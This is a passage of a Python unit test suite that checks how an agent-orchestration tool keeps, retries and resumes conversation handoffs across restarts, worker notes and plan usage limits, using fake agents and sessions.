        self.assertNotIn(str(posted), first)
        self.assertEqual(self.posts(), posts)

    def winding_record(self, lane, card, note, **more):
        """The record an operator leaves mid-handoff: three workers paused (one note kept), the conversation at
        35 percent, as on Nov 25."""
        self.rewrite(lane, state="running", usage={"used": 70000, "size": 200000},
                     handoff={"stage": "winding", "since": FIXED, "doc": None, "tries": 0, "late": False,
                              "wound": LATER - 347,
                              "notes": [{"key": "worker-1", "card": card, "name": "worker-demo-1", "path": str(note)}]},
                     **more)

    def test_an_operator_that_starts_mid_handoff_keeps_the_winding_record_until_the_boards_threshold_comes(self):
        # Nov 25: a newer operator started mid-handoff, judged the 35 percent conversation by a built-in 67
        # before the board's saved 33 arrived, and wiped the record with the workers' notes. Now nothing is
        # judged before the board's threshold comes, and a winding handoff is kept whatever it is
        mine, lane, folder, handoffs = self.writes("nov25")
        card = self.say(lane, "Worker's card", "words of the worker's card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the worker's card")
        mine.close_all()
        handoffs.mkdir(parents=True, exist_ok=True)
        note = handoffs / "worker-20261106-demo-1.md"
        note.write_text("A worker's note: the icon is half done.\n")
        note.chmod(0o600)
        self.winding_record(lane, card, note)
        before = self.entry(lane)["handoff"]
        self.use(70000)
        with mock.patch.object(lanes, "now", lambda: LATER):
            again = self.generation(FAKE_ACP_HANDOFF_TEXT=DOC, FAKE_ACP_HANDOFF="write", sent=False)
            again.wait_seconds = 2
            for thread in again.reload():
                thread.join(60)
            time.sleep(1.5)
            self.assertIsNone(again.handoff_percent)
            self.assertEqual(self.entry(lane)["handoff"], before)       # nothing judged, nothing wiped
            self.assertEqual(self.logged("new_session"), ["fake-session-1"])
            again.follow_handoff("33")      # the board's answer, seconds later
            self.assertTrue(until(lambda: self.logged("new_session") == ["fake-session-1", "fake-session-2"], 40),
                            (self.entry(lane), again.notes))
            self.assertTrue(until(lambda: any(str(note) in p for p in self.prompts_sent()), 20), again.notes)
        self.assertFalse(any("no longer due" in n for n in again.notes), again.notes)

    def test_a_threshold_raised_while_winding_or_a_compaction_does_not_cancel_the_handoff(self):
        self.no_handoff()
        self.use(1000)
        mine, lane, folder = self.started("raised-winding")
        agent = mine._running[lane]
        notes = [{"key": "worker-1", "card": "c1", "name": "worker-demo-1", "path": str(self.root / "n.md")}]
        winding = {"stage": "winding", "since": FIXED, "doc": None, "tries": 0, "late": False, "notes": notes}
        agent._record_own(handoff=dict(winding))
        mine.follow_handoff(80)         # raised above the conversation's 35 percent
        agent._judge({"used": 70000, "size": 200000}, "threshold")
        agent._judge({"used": 20000, "size": 200000}, "compacted")
        self.assertEqual(self.entry(lane)["handoff"], winding)
        # a handoff that is writing its doc is kept too
        writing = {"stage": "writing", "since": FIXED, "doc": None, "tries": 1, "notes": notes}
        agent._record_own(handoff=dict(writing))
        agent._judge({"used": 20000, "size": 200000}, "threshold")
        self.assertEqual(self.entry(lane)["handoff"], writing)
        # one due again with the notes of workers it stopped (its doc turn rolled back, its doc was lost) still owes
        # them to the new conversation: a compaction or a raised threshold keeps it too
        (self.root / "n.md").write_text("A worker's note.\n")
        again = {"stage": "due", "since": FIXED, "doc": None, "tries": 2, "notes": notes}
        agent._record_own(handoff=dict(again))
        agent._judge({"used": 20000, "size": 200000}, "compacted")
        agent._judge({"used": 20000, "size": 200000}, "threshold")
        self.assertEqual(self.entry(lane)["handoff"], again)
        # and so does a worker stopped before it wrote its note
        bare = [{"key": "worker-2", "card": "c2", "name": "worker-demo-2", "path": str(self.root / "none.md"),
                 "stopped": True}]
        again = {"stage": "due", "since": FIXED, "doc": None, "tries": 2, "notes": bare}
        agent._record_own(handoff=dict(again))
        agent._judge({"used": 20000, "size": 200000}, "compacted")
        self.assertEqual(self.entry(lane)["handoff"], again)
        # an entry of a worker that ended on its own, its result posted and no note left, owes nothing: dropped
        done = [{"key": "worker-3", "card": "c3", "name": "worker-demo-3", "path": str(self.root / "none.md")}]
        agent._record_own(handoff={"stage": "due", "since": FIXED, "doc": None, "tries": 2, "notes": done})
        agent._judge({"used": 20000, "size": 200000}, "compacted")
        self.assertIsNone(self.entry(lane)["handoff"])
        # a merely due handoff is still dropped
        agent._record_own(handoff={"stage": "due", "since": FIXED, "doc": None, "tries": 0})
        agent._judge({"used": 70000, "size": 200000}, "threshold")
        self.assertIsNone(self.entry(lane)["handoff"])

    def test_the_default_threshold_is_33_and_none_saved_is_33(self):
        self.assertEqual(agent_names.HANDOFF_DEFAULT, 33)
        self.assertEqual(agent_names.handoff_percent(None), 33)
        self.assertIsNone(lanes._threshold(types.SimpleNamespace(handoff_percent=None)))
        self.assertIsNone(lanes._over({"used": 190000, "size": 200000}, None))
        self.assertTrue(lanes._over({"used": 66000, "size": 200000}, agent_names.HANDOFF_DEFAULT))
        self.assertFalse(lanes._over({"used": 65999, "size": 200000}, agent_names.HANDOFF_DEFAULT))

    def test_an_operator_mid_handoff_is_not_replaced(self):
        for stage in ("winding", "writing"):
            record = self.folder / "agents.json"
            lane = "lane-%s" % stage
            record.write_text(json.dumps({"agents": [{"lane": lane, "state": "running",
                                                      "handoff": {"stage": stage}}]}))
            self.assertEqual(lanes.mid_turn(self.folder), [lane])
        record.write_text(json.dumps({"agents": [{"lane": "x", "state": "running", "handoff": {"stage": "due"}}]}))
        self.assertEqual(lanes.mid_turn(self.folder), [])

    def test_a_half_written_handoff_goes_back_to_due_and_is_tried_at_once_at_the_operators_start(self):
        lane, folder, handoffs = self.left_running("killed", stage="writing", since=FIXED,
                                                   doc=None, tries=1)
        self.rewrite(lane, handoff={"stage": "writing", "since": FIXED, "doc": str(handoffs / "handoff-lost.md"),
                                    "tries": 1})
        with mock.patch.object(lanes, "now", lambda: LATER):
            again = self.again(FAKE_ACP_HANDOFF="write")
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), again.notes))
            self.assertTrue(self.said(again, "the handoff of lane %s did not go ahead (the operator or the app ended "
                                             "during its turn, which was lost)" % lane), again.notes)
        self.assertEqual(self.tries(lane), 2)
        self.assertEqual(len(self.handoff_prompts()), 1)

    def test_a_card_picking_up_an_off_due_conversation_still_answers_the_card_before_the_doc(self):
        mine, lane, folder, handoffs = self.writes("pickup-first")
        mine.close_all()
        self.rewrite(lane, state="off", usage={"used": 150000, "size": 200000},
                     handoff={"stage": "due", "since": FIXED, "doc": None, "tries": 0})
        self.use(150000)
        again = self.again(FAKE_ACP_HANDOFF="write")
        self.assertEqual(again.running(), [])
        card = self.next_card(again, lane, folder, "words that start it")
        self.assertEqual(self.reply_of(card), "ECHO: words that start it")
        seen = self.prompts_seen()
        mine_at = [i for i, p in enumerate(seen) if "words that start it" in p]
        asked = [i for i, p in enumerate(seen) if ASKED in p]
        self.assertTrue(mine_at, seen)
        if asked:
            self.assertLess(mine_at[0], asked[0])

    def test_a_card_waiting_when_the_operator_starts_is_answered_before_the_doc(self):
        lane, folder, handoffs = self.left_running("card-at-start", stage="due", since=FIXED, doc=None, tries=0)
        # a card sent while no operator ran (an update, a quit): it waits on the board for the lane, past the
        # board's typing hold
        card = self.say(lane, "Meanwhile", "words sent while the operator was away")
        time.sleep(4)
        with mock.patch.object(lanes, "now", lambda: LATER):
            again = self.again(FAKE_ACP_HANDOFF="write")
            self.assertEqual(self.reply_of(card), "ECHO: words sent while the operator was away", again.notes)
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), again.notes))
        seen = self.prompts_seen()
        mine_at = [i for i, p in enumerate(seen) if "words sent while the operator was away" in p]
        asked = [i for i, p in enumerate(seen) if ASKED in p]
        self.assertTrue(mine_at and asked and mine_at[0] < asked[0], seen)
        self.assertNotIn("The icon is approved", seen[mine_at[0]])      # the old conversation answered it
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])
        self.assertEqual(len(self.handoff_prompts()), 1)

    def test_a_due_handoff_whose_folder_is_renamed_is_written_at_once_in_the_new_folder(self):
        mine, lane, folder, handoffs = self.writes("rename-due")
        mine.handoff_instructions = str(self.root / "no-skill.md")
        self.due_now(lane)
        self.assertTrue(until(lambda: self.said(mine, "did not start: Facilitator's handoff instructions are missing"), 15))
        # the instructions are there again, and nothing of the agent runs: the folder's rename brings it back with no card
        mine.handoff_instructions = str(self.skill)
        new = folder.parent / "rename-due-renamed"
        folder.rename(new)
        with mock.patch.object(lanes, "now", lambda: LATER):
            for thread in mine.follow_folders({lane: str(new.resolve())}):
                thread.join(60)
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), mine.notes))
        self.assertEqual(self.logged("picked_up")[-1]["cwd"], str(new.resolve()))
        self.assertEqual(len(self.handoff_prompts()), 1)
        self.assertFalse(any("nothing open" in n for n in mine.notes), mine.notes)

    def test_lanes_with_nothing_open_or_a_doc_written_are_not_brought_back_at_the_operators_start(self):
        for name, marks in (("none", None),
                            ("written", {"stage": "written", "since": FIXED, "doc": "gone.md", "tries": 1}),
                            ("fresh", {"stage": "fresh due", "since": FIXED, "doc": "gone.md", "tries": 1})):
            mine, lane, folder, handoffs = self.writes("off-" + name)
            mine.close_all()
            self.rewrite(lane, state="running", handoff=marks)
            again = self.again(FAKE_ACP_HANDOFF="write")
            self.assertEqual(again.running(), [], name)
            again.close_all()

    def test_a_doc_kept_before_the_operator_ended_starts_the_new_conversation_at_the_next_card(self):
        mine, lane, folder, handoffs = self.writes("written-restart")
        mine.close_all()
        doc = self.doc_of(handoffs, lane)
        doc.write_text(DOC)
        # as an operator that ended between the doc and the end leaves the record
        self.rewrite(lane, state="running", handoff={"stage": "written", "since": FIXED, "doc": str(doc), "tries": 1})
        again = self.again(FAKE_ACP_HANDOFF="write")
        self.use(20000)
        card = self.next_card(again, lane, folder, "words after the restart")
        self.assertEqual(self.reply_of(card), "ECHO: words after the restart")
        self.assertEqual(self.picked_up(), [])
        self.assertTrue(self.prompts_seen()[-1].startswith(self.first_prompt(lane, folder, card, text=DOC)))
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))
        self.assertEqual((self.entry(lane)["past_sessions"], self.entry(lane)["handoff"]), (["fake-session-1"], None))
        self.assertTrue(any("was kept before its conversation ended" in n for n in again.notes), again.notes)
        # the restart cut its listing off: it is listed once it is read again
        self.assertEqual(self.moc(lane), ["- [[%s]]" % doc.stem])

    def test_a_doc_an_earlier_operator_kept_in_the_internal_folder_is_read_where_it_is_and_nothing_there_changes(self):
        internal, _ = self.internal(self.allowed / "earlier-doc")
        mine, lane, folder, handoffs = self.writes("earlier-doc")
        mine.close_all()
        doc = internal / "handoff-20261106-earlier-doc-haiku-auto-2213.md"
        doc.write_text(DOC)
        before = self.snapshot(internal)
        # as an operator from before the handoffs folder leaves the record: written, its doc in the internal folder
        self.rewrite(lane, state="running", handoff={"stage": "written", "since": FIXED, "doc": str(doc), "tries": 1})
        again = self.again(FAKE_ACP_HANDOFF="write")
        self.use(20000)
        card = self.next_card(again, lane, folder, "words after the update")
        self.assertEqual(self.reply_of(card), "ECHO: words after the update")
        self.assertTrue(self.prompts_seen()[-1].startswith(self.first_prompt(lane, folder, card, text=DOC)))
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))
        self.assertEqual(self.snapshot(internal), before)
        self.assertEqual(self.moc(lane), [])

    def test_a_kept_doc_that_is_gone_sends_the_handoff_back_to_due_and_the_conversation_goes_on(self):
        mine, lane, folder, handoffs = self.writes("written-gone")
        mine.close_all()
        gone = handoffs / "handoff-gone.md"
        self.rewrite(lane, state="off", handoff={"stage": "written", "since": FIXED, "doc": str(gone), "tries": 1})
        again = self.again(FAKE_ACP_HANDOFF="write")
        self.use(1000)
        card = self.next_card(again, lane, folder, "words after the restart")
        self.assertEqual(self.reply_of(card), "ECHO: words after the restart")
        self.assertEqual(self.picked_up(), [("resume", "fake-session-1")])
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])
        self.assertTrue(self.said(again, "its handoff doc handoff-gone.md is gone"), again.notes)
        self.assertTrue(self.said(again, "the handoff of lane %s is due again: a new doc is written at its "
                                         "conversation's next safe moment (try 1 done)" % lane))
        # due again with the try kept; the report under the threshold then clears it
        self.assertTrue(until(lambda: self.entry(lane)["handoff"] is None, 10))

    def test_after_a_restart_at_fresh_due_the_next_card_starts_the_new_conversation_from_the_docs_file(self):
        mine, lane, folder, handoffs = self.writes("fresh-restart")
        self.ended_for_doc(lane)
        self.assertTrue(until(lambda: mine.running() == [], 15))
        mine.close_all()
        again = self.again(FAKE_ACP_HANDOFF="write")
        self.assertEqual(again.running(), [])
        self.use(20000)
        card = self.next_card(again, lane, folder, "words after the restart")
        self.assertEqual(self.reply_of(card), "ECHO: words after the restart")
        self.assertEqual(self.picked_up(), [])
        self.assertTrue(self.prompts_seen()[-1].startswith(self.first_prompt(lane, folder, card, text=DOC)))
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))

    def test_an_emptied_doc_at_fresh_due_sends_the_handoff_back_to_due_and_the_old_conversation_answers(self):
        mine, lane, folder, handoffs = self.writes("fresh-emptied")
        self.ended_for_doc(lane)
        self.assertTrue(until(lambda: mine.running() == [], 15))
        mine.close_all()
        self.doc_of(handoffs, lane).write_text("  \n")
        again = self.again(FAKE_ACP_HANDOFF="write")
        self.use(1000)
        card = self.next_card(again, lane, folder, "words after the restart")
        self.assertEqual(self.reply_of(card), "ECHO: words after the restart")
        self.assertEqual(self.picked_up(), [("resume", "fake-session-1")])
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])
        kept = self.entry(lane)
        self.assertEqual((kept["session"], kept["fresh"], kept.get("past_sessions")), ("fake-session-1", None, None))
        self.assertTrue(self.said(again, "can no longer be used (its file is empty)"), again.notes)
        self.assertNotIn(PREVIOUS_WORDS, self.prompts_seen()[-1])

    # -- the new conversation's first turn: its own open work comes back to it
    def test_a_restart_while_the_new_conversations_first_turn_waits_on_a_worker_tells_that_conversation(self):
        board = {"FAKE_ACP_BOARD": self.board.base, "FAKE_ACP_KEY_FILE": str(self.board.key_file)}
        mine, lane, folder = self.started("gap-worker", FAKE_ACP_HOLD="1", **board)
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        held = self.next_card(mine, lane, folder, "please start a worker for me")
        self.assertEqual(self.reply_of(held), "Dispatched. The worker is running.")
        self.assertTrue(until(lambda: not self.board.holds_claim(lane), 10))
        self.assertEqual(self.entry(lane)["working"], [held])
        mine.close_all()
        again = self.generation(FAKE_ACP_HOLD="1", **board)
        for thread in again.reload():
            thread.join(60)
        self.assertEqual(again.running(), [lane], again.notes)
        # the new conversation, which started the worker, is the one told it ended; the old one is never resumed
        self.assertEqual(self.picked_up(), [("resume", "fake-session-2")])
        told = lanes.cards.workers_cut_off_text(held, [], "fake", held_open=True)     # its own turn on the card too
        self.assertTrue(until(lambda: self.prompts_seen()[-1] == told, 10))
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10), again.notes)
        self.assertEqual(self.entry(lane)["past_sessions"], ["fake-session-1"])
        time.sleep(1)
        self.assertEqual(self.posts()[held], 1)     # the operator posts nothing for that message

    def test_a_restart_while_the_new_conversations_first_turn_asks_for_an_ok_brings_that_conversation_back(self):
        mine, lane, folder = self.started("gap-ask", FAKE_ACP_PERMISSION="both")
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        card = self.next_card(mine, lane, folder, "run something")
        self.assertTrue(until(lambda: (self.entry(lane) or {}).get("asking"), 15), mine.notes)
        self.assertEqual(self.posts()[card], 1)     # the request, asked on the card
        mine.close_all()
        again = self.generation(FAKE_ACP_PERMISSION="both")
        for thread in again.reload():
            thread.join(60)
        self.assertEqual(self.picked_up(), [("resume", "fake-session-2")])
        # the person's answer goes to the conversation that asked, with the line saying its request had ended
        self.board.say(card, "1")
        reply = until(lambda: self.posts()[card] == 2 and self.board.card(card).get("reply"), 40)
        self.assertTrue(reply and reply.startswith("ECHO: "), reply)
        self.assertTrue(self.prompts_seen()[-1].endswith(lanes.cards.ENDED_NOTE))
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10), again.notes)

    def test_a_worker_the_new_conversation_started_before_it_answered_is_kept_in_the_marks_copy_and_told_after_a_restart(self):
        ends = self.root / ("ends-%d" % Handoff.count)
        ends.mkdir()
        mine, lane, folder = self.started("gap-background", {"background_subagents": True}, FAKE_ACP_WORKERS=str(ends),
                                          FAKE_ACP_PERMISSION="both")
        self.assertTrue(mine.start_fresh(lane, HANDOFF))
        # the new conversation starts a background worker and then asks for an OK: its first turn is open
        card = self.next_card(mine, lane, folder, "run something, then start a background worker called alpha")
        kept = {"card": card, "name": "alpha", "id": "a1", "call": "toolu_w1"}
        copy = lambda: ((self.entry(lane) or {}).get("fresh") or {}).get("entry") or {}
        self.assertTrue(until(lambda: copy().get("workers") == [kept], 20), (copy(), mine.notes[-5:]))
        # the record is still the previous conversation's, whose workers it does not hold; the mark's copy is the
        # new conversation's own, which a restart brings back with them
        self.assertEqual(self.entry(lane)["workers"], [])
        self.assertEqual(copy()["session"], "fake-session-2")
        # a restart brings the new conversation back, never the old one, and tells it of the worker, with its ID
        mine.close_all()
        again = self.generation({"background_subagents": True}, FAKE_ACP_WORKERS=str(ends), FAKE_ACP_PERMISSION="both")
        for thread in again.reload():
            thread.join(60)
        self.assertEqual(again.running(), [lane], again.notes)
        self.assertEqual(self.picked_up(), [("resume", "fake-session-2")])
        told = lanes.cards.workers_cut_off_text(card, [kept], "fake")
        # (not told what it is a second time: it had been, with its first card)
        self.assertTrue(until(lambda: told in self.prompts_seen(), 30), self.prompts_seen()[-2:])
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 20), again.notes)
        self.assertEqual(self.entry(lane)["past_sessions"], ["fake-session-1"])
        self.assertTrue(until(lambda: self.entry(lane)["cut_off_workers"] == [], 20), self.entry(lane))
        self.assertEqual(self.entry(lane)["workers"], [kept])

    # -- the new conversation does not start, or fails before it answers
    def test_a_new_conversation_that_cannot_start_counts_a_try_and_the_old_one_writes_a_new_doc_and_ends_again_with_no_limit(self):
        mine, lane, folder, handoffs = self.writes("fresh-fails")
        self.ended_for_doc(lane)
        first_doc = self.doc_of(handoffs, lane)
        self.assertTrue(until(lambda: mine.running() == [], 15))
        mine.table["fake"]["env"]["FAKE_ACP_NEW_SESSION"] = "fail"
        second = self.next_card(mine, lane, folder, "words of the second card")
        self.assertEqual(self.reply_of(second), "ECHO: words of the second card")
        self.assertEqual(self.picked_up(), [("resume", "fake-session-1")])
        self.assertTrue(self.said(mine, "it is tried again (try 2 done)"), mine.notes)
        # the old conversation, picked up again, answered that card, which its doc cannot hold: the mark of the new
        # conversation is cleared and the handoff is due again with its tries, so a new doc is written at its next
        # safe moment, not the old one again
        self.assertTrue(self.said(mine, "its conversation, picked up again, is at work again, which its handoff doc "
                                        "does not hold"), mine.notes)
        self.assertTrue(until(lambda: len(self.handoff_prompts()) == 2, 30), mine.notes)
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due" and self.tries(lane) == 3, 20), self.entry(lane))
        second_doc = Path(self.entry(lane)["handoff"]["doc"])
        self.assertNotEqual(second_doc, first_doc)
        self.assertTrue(until(lambda: self.logged("closed") == ["fake-session-1", "fake-session-1"], 20), mine.notes)
        self.assertTrue(until(lambda: mine.running() == [], 15))
        # the third try fails too: the old conversation answers another card, and writes a third doc
        third = self.next_card(mine, lane, folder, "words of the third card")
        self.assertEqual(self.reply_of(third), "ECHO: words of the third card")
        self.assertTrue(until(lambda: len(self.handoff_prompts()) == 3, 30), mine.notes)
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due" and self.tries(lane) == 5, 20), self.entry(lane))
        third_doc = Path(self.entry(lane)["handoff"]["doc"])
        self.assertEqual(self.said(mine, "is left after"), 0)
        self.assertTrue(until(lambda: self.logged("closed") == ["fake-session-1"] * 3, 20), mine.notes)
        self.assertTrue(until(lambda: mine.running() == [], 15))
        for doc in (first_doc, second_doc, third_doc):
            self.assertTrue(doc.exists())       # nothing is deleted
        # the new conversation can start now: the next card starts it from the newest doc
        del mine.table["fake"]["env"]["FAKE_ACP_NEW_SESSION"]
        self.use(20000)
        fourth = self.next_card(mine, lane, folder, "words of the fourth card")
        self.assertEqual(self.reply_of(fourth), "ECHO: words of the fourth card")
        self.assertTrue(self.prompts_seen()[-1].startswith(self.first_prompt(lane, folder, fourth, "Second", DOC)),
                        self.prompts_seen()[-1])
        self.assertTrue(until(lambda: self.entry(lane)["session"] != "fake-session-1", 20), self.entry(lane))
        self.assertTrue(until(lambda: self.entry(lane)["handoff"] is None and self.entry(lane)["fresh"] is None, 10))
        self.assertEqual((self.posts()[second], self.posts()[third], self.posts()[fourth]), (1, 1, 1))

    def test_when_neither_conversation_starts_the_card_is_answered_by_the_start_failure_reply(self):
        mine, lane, folder, handoffs = self.writes("both-fail")
        self.ended_for_doc(lane)
        self.assertTrue(until(lambda: mine.running() == [], 15))
        trouble = self.root / "trouble-both-fail.json"
        trouble.write_text(json.dumps({"left": lanes.PICK_UP_TRIES, "how": "error"}))
        mine.table["fake"]["env"].update(FAKE_ACP_NEW_SESSION="fail", FAKE_ACP_RESUME_TROUBLE=str(trouble))
        card = self.next_card(mine, lane, folder, "words of the second card")
        reply = self.reply_of(card, 60)
        self.assertTrue(reply.startswith("The fake agent did not start: "), reply)
        self.assertTrue(reply.endswith(lanes.cards.START_AGAIN), reply)
        kept = self.entry(lane)
        self.assertEqual((kept["session"], kept.get("past_sessions")), ("fake-session-1", None))
        self.assertEqual((kept["handoff"]["stage"], kept["handoff"]["tries"]), ("fresh due", 2))
        self.assertIsInstance(kept["fresh"], dict)
        self.assertTrue(self.doc_of(handoffs, lane).exists())
        self.assertEqual(self.posts()[card], 1)

    def test_a_new_conversation_that_fails_on_its_first_card_counts_a_try_and_the_mark_stays(self):
        mine, lane, folder, handoffs = self.writes("first-fails", FAKE_ACP_CRASH="1")
        self.ended_for_doc(lane)
        self.assertTrue(until(lambda: mine.running() == [], 15))
        mine.record.update(lane, handoff={**self.entry(lane)["handoff"], "tries": 2})     # past what was once its last
        card = self.next_card(mine, lane, folder, "crash here")
        self.assertTrue(until(lambda: self.entry(lane)["state"] == "failed", 20), mine.notes)
        self.assertTrue(until(lambda: self.tries(lane) == 3, 10), mine.notes)
        kept = self.entry(lane)
        # no limit: the mark stays, so the lane's next start tries the new conversation again from the same doc
        self.assertEqual((kept["session"], kept["handoff"]["stage"]), ("fake-session-1", "fresh due"))
        self.assertIsInstance(kept["fresh"], dict)
        self.assertEqual(kept["failures"], {"card": card, "count": 1})
        self.assertTrue(self.said(mine, "it is tried again (try 3 done)"), mine.notes)
        self.assertEqual(self.said(mine, "is left after"), 0)

    # -- the plan's limit
    def claude(self, name, model="haiku", **env):
        """A running Claude Code lane (the stand-in under Claude Code's name, so the plan's limits apply), its
        handoff able to go ahead, the limits file in the scratch folder. model is the one it is started on
        (FAKE_ACP_MODELS=catalog lists opus and fable)."""
        self.goes_ahead()
        self.use(1000)
        lane, folder = self.lane(name)
        table = {"claude": {"label": "The fake agent", "program": sys.executable, "args": [FAKE],
                            "env": {**self.env, "FAKE_ACP_HANDOFF_TEXT": DOC, **env}}}
        limits = self.root / ("claude-limits-%s.json" % name)
        notes = []
        mine = lanes.Lanes(self.folder, self.board.base, self.board.key_file, table=table, home=str(self.allowed),
                           note=notes.append, session_meta={"marker": "meta"}, limits_file=str(limits))
        mine.notes, mine.wait_seconds, mine.handoff_instructions = notes, 2, str(self.skill)
        mine.handoff_percent = agent_names.HANDOFF_DEFAULT      # the board's threshold has come: none saved
        self.addCleanup(mine.close_all)
        mine.start(lane, "claude", "", model, str(folder), name)
        return mine, lane, folder, self.handoffs_of(lane), limits

    def test_a_handoff_turn_the_plans_limit_refuses_rolls_back_and_no_turn_starts_while_it_lasts(self):
        mine, lane, folder, handoffs, limits = self.claude("limit", FAKE_ACP_HANDOFF="limit")
        before = self.posts()
        card = self.due_now(lane)
        self.assertTrue(until(lambda: self.said(mine, "the handoff of lane %s did not go ahead (its agent refused the "
                                                      "turn" % lane), 20), mine.notes)
        self.assertEqual((self.stage(lane), self.tries(lane)), ("due", 1))
        self.assertEqual((self.entry(lane)["state"], mine.running()), ("running", [lane]))     # not failed
        self.assertEqual(json.loads(limits.read_text())["five_hour"]["used_percentage"], 100)
        # it takes its next card, and no handoff turn starts while the limit lasts
        nxt = self.say(lane, "Next", "words at the limit")
        self.assertEqual(self.reply_of(nxt), "ECHO: words at the limit")
        self.assertTrue(until(lambda: self.said(mine, "did not start: the Claude plan's five-hour limit is at 100%"),
                              15), mine.notes)
        time.sleep(2.5)
        self.assertEqual(len(self.handoff_prompts()), 1)
        self.assertEqual(self.posts(), {**before, card: 1, nxt: 1})

    def test_a_handoff_turn_refused_with_the_sdks_usage_limit_error_rolls_back_as_any_refusal_does(self):
        # guard: the error that tells a plan has run out (acp.plan_used_up) changes nothing for a threshold handoff
        mine, lane, folder, handoffs, limits = self.claude("sdk-limit", FAKE_ACP_HANDOFF="out")
        before = self.posts()
        card = self.due_now(lane)
        self.assertTrue(until(lambda: self.said(mine, "the handoff of lane %s did not go ahead (its agent refused the "
                                                      "turn" % lane), 20), mine.notes)
        self.assertEqual((self.stage(lane), self.tries(lane)), ("due", 1))
        self.assertEqual((self.entry(lane)["state"], mine.running()), ("running", [lane]))     # not failed
        self.assertEqual(list(handoffs.glob("handoff-*")), [])
        nxt = self.say(lane, "Next", "words after the error")
        self.assertEqual(self.reply_of(nxt), "ECHO: words after the error")
        self.assertEqual(self.posts(), {**before, card: 1, nxt: 1})
        self.assertFalse(self.said(mine, "separate"))       # no other agent was started for it
        self.assertEqual((self.picked_up(), list(handoffs.glob("conversation-*")), mine._elsewhere), ([], [], set()))

    def test_a_handoff_turn_under_way_is_stopped_when_the_plan_reaches_99_percent_with_no_try_counted(self):
        mine, lane, folder, handoffs, limits = self.claude("limit-stop", FAKE_ACP_HANDOFF="late")
        self.due_now(lane)
        self.assertTrue(until(lambda: len(self.handoff_prompts()) == 1, 20), mine.notes)
        limits.write_text(json.dumps({"seven_day": {"used_percentage": 99, "resets_at": time.time() + 3600}}))
        self.assertTrue(until(lambda: self.said(mine, "did not go ahead (the Claude plan's weekly limit reached 99%, "
                                                      "at or above 99%, so its turn was stopped)"), 20), mine.notes)
        self.assertEqual((self.stage(lane), self.tries(lane)), ("due", 0))
        self.assertEqual(mine.running(), [lane])
        nxt = self.say(lane, "Next", "words at the limit")
        self.assertEqual(self.reply_of(nxt), "ECHO: words at the limit")
        self.assertTrue(until(lambda: self.said(mine, "did not start: the Claude plan's weekly limit is at 99%"), 15))
        self.assertEqual(len(self.handoff_prompts()), 1)

    def fable_limit(self, limits, used):
        limits.write_text(json.dumps({"seven_day_overage_included": {"used_percentage": used,
                                                                      "resets_at": time.time() + 3600}}))

    def test_a_conversation_on_fable_starts_no_handoff_at_98_percent_of_the_fable_window(self):
        mine, lane, folder, handoffs, limits = self.claude("fable-98", "fable", FAKE_ACP_MODELS="catalog",
                                                           FAKE_ACP_HANDOFF="write")
        self.assertEqual(mine._running[lane].word, "fable")
        self.fable_limit(limits, 98)
        before = self.posts()
        card = self.due_now(lane)
        self.assertTrue(until(lambda: self.said(mine, "did not start: the Claude plan's weekly Fable limit is at 98%, "
                                                      "at or above 98%"), 20), mine.notes)
        time.sleep(2.5)
        self.assertEqual(self.handoff_prompts(), [])
        self.assertEqual((self.stage(lane), self.tries(lane)), ("due", 0))
        nxt = self.say(lane, "Next", "words at the fable limit")
        self.assertEqual(self.reply_of(nxt), "ECHO: words at the fable limit")      # the card is answered as ever
        self.assertEqual(self.posts(), {**before, card: 1, nxt: 1})
        self.assertEqual(self.said(mine, "did not start"), 1)

    def test_a_conversation_on_opus_writes_its_handoff_at_98_percent_of_the_fable_window(self):
        mine, lane, folder, handoffs, limits = self.claude("opus-98", "opus", FAKE_ACP_MODELS="catalog",
                                                           FAKE_ACP_HANDOFF="write")
        self.assertEqual(mine._running[lane].word, "opus")
        self.fable_limit(limits, 98)
        self.due_now(lane)
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 20), mine.notes)
        self.assertEqual(len(self.handoff_prompts()), 1)
        self.assertEqual(self.said(mine, "did not start"), 0)

    def test_a_handoff_turn_on_fable_is_stopped_at_99_percent_of_the_fable_window_with_no_try_counted(self):
        mine, lane, folder, handoffs, limits = self.claude("fable-stop", "fable", FAKE_ACP_MODELS="catalog",
                                                           FAKE_ACP_HANDOFF="late")
        self.fable_limit(limits, 50)
        self.due_now(lane)
        self.assertTrue(until(lambda: len(self.handoff_prompts()) == 1, 20), mine.notes)
        self.fable_limit(limits, 99)
        self.assertTrue(until(lambda: self.said(mine, "did not go ahead (the Claude plan's weekly Fable limit reached "
                                                      "99%, at or above 99%, so its turn was stopped)"), 20), mine.notes)
        self.assertEqual((self.stage(lane), self.tries(lane)), ("due", 0))
        self.assertEqual(mine.running(), [lane])

    def test_a_handoff_turn_on_opus_is_not_stopped_at_99_percent_of_the_fable_window(self):
        mine, lane, folder, handoffs, limits = self.claude("opus-stop", "opus", FAKE_ACP_MODELS="catalog",
                                                           FAKE_ACP_HANDOFF="write", FAKE_ACP_HANDOFF_SECONDS="4")
        self.fable_limit(limits, 50)
        self.due_now(lane)
        self.assertTrue(until(lambda: len(self.handoff_prompts()) == 1, 20), mine.notes)
        self.fable_limit(limits, 99)        # while the turn is under way
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), mine.notes)
        self.assertEqual(self.said(mine, "so its turn was stopped"), 0)
        self.assertEqual(self.tries(lane), 1)

    # -- the setting
    def test_with_a_doc_kept_a_pick_of_the_other_agent_starts_it_from_the_doc(self):
        mine, lane, folder, handoffs = self.writes("other-agent")
        mine.close_all()
